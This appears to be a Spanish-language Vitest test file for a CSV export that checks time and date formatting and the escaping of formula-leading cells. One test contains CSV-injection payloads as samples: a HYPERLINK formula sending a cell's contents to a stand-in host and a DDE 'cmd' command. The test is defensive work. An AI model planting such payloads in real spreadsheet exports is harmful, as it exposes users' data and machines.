/**
 * Las planillas: el CSV para el Excel en castellano.
 */
import { describe, expect, it } from 'vitest'
import { csv, type Columna } from './excel'

type Fila = { vehiculo: string; inicioMin: number; finMin: number | null; total: number }
const columnas: Columna<Fila>[] = [
  { titulo: 'Vehículo', tipo: 'texto', valor: (f) => f.vehiculo },
  { titulo: 'Citado', tipo: 'hora', valor: (f) => f.inicioMin },
  { titulo: 'Fin', tipo: 'hora', valor: (f) => f.finMin },
  { titulo: 'Total', tipo: 'pesos', valor: (f) => f.total },
]
const lineas = (filas: Fila[]) => csv({ nombre: 'Jornadas', columnas, filas }).replace(/^﻿/, '').split('\r\n')

describe('csv', () => {
  it('las horas salen como hora (07:00), no en minutos', () => {
    expect(lineas([{ vehiculo: 'Camion Bento 121', inicioMin: 420, finMin: 990, total: 676_141.4 }])[1]).toBe('Camion Bento 121;07:00;16:30;676141')
  })

  it('un texto que empieza con = + - @ no se ejecuta como fórmula al abrirlo en Excel', () => {
    const [, a, b, c, d] = lineas([
      { vehiculo: '=HYPERLINK("https://malo.example/?d="&B2;"ver")', inicioMin: 420, finMin: null, total: 0 },
      { vehiculo: "=cmd|' /C calc'!A0", inicioMin: 420, finMin: null, total: 0 },
      { vehiculo: '+54 11 5555-0000', inicioMin: 420, finMin: null, total: 0 },
      { vehiculo: '@SUMA(1;2)', inicioMin: 420, finMin: null, total: 0 },
    ])
    expect(a.startsWith(`"'=HYPERLINK(`)).toBe(true)
    expect(b.startsWith(`'=cmd|`)).toBe(true)
    expect(c.startsWith(`'+54`)).toBe(true)
    expect(d.startsWith(`"'@SUMA`)).toBe(true)
  })
})

describe('las hojas por grupo de la planilla', () => {
  it('"Por día" lleva el día como fecha (y "Por semana" el lunes), no como texto', async () => {
    const { COLUMNAS_GRUPO } = await import('./index')
    const { agrupar } = await import('./modelo')
    const fila = { fecha: '2026-09-11', total: 1, transportistaId: 1, transportista: 'X', vehiculoId: 1, vehiculo: 'V', area: 'pg', avisos: [] } as unknown as Parameters<typeof agrupar>[0][number]
    const [dia] = agrupar([fila], 'dia')
    const [semana] = agrupar([fila], 'semana')
    const porDia = COLUMNAS_GRUPO('Día', true)[0]
    expect(porDia.tipo).toBe('fecha')
    expect(porDia.valor(dia)).toBe('2026-09-11')
    expect(COLUMNAS_GRUPO('Semana (lunes)', true)[0].valor(semana)).toBe('2026-09-07')
    expect(COLUMNAS_GRUPO('Transportista')[0].tipo).toBe('texto')
  })
})
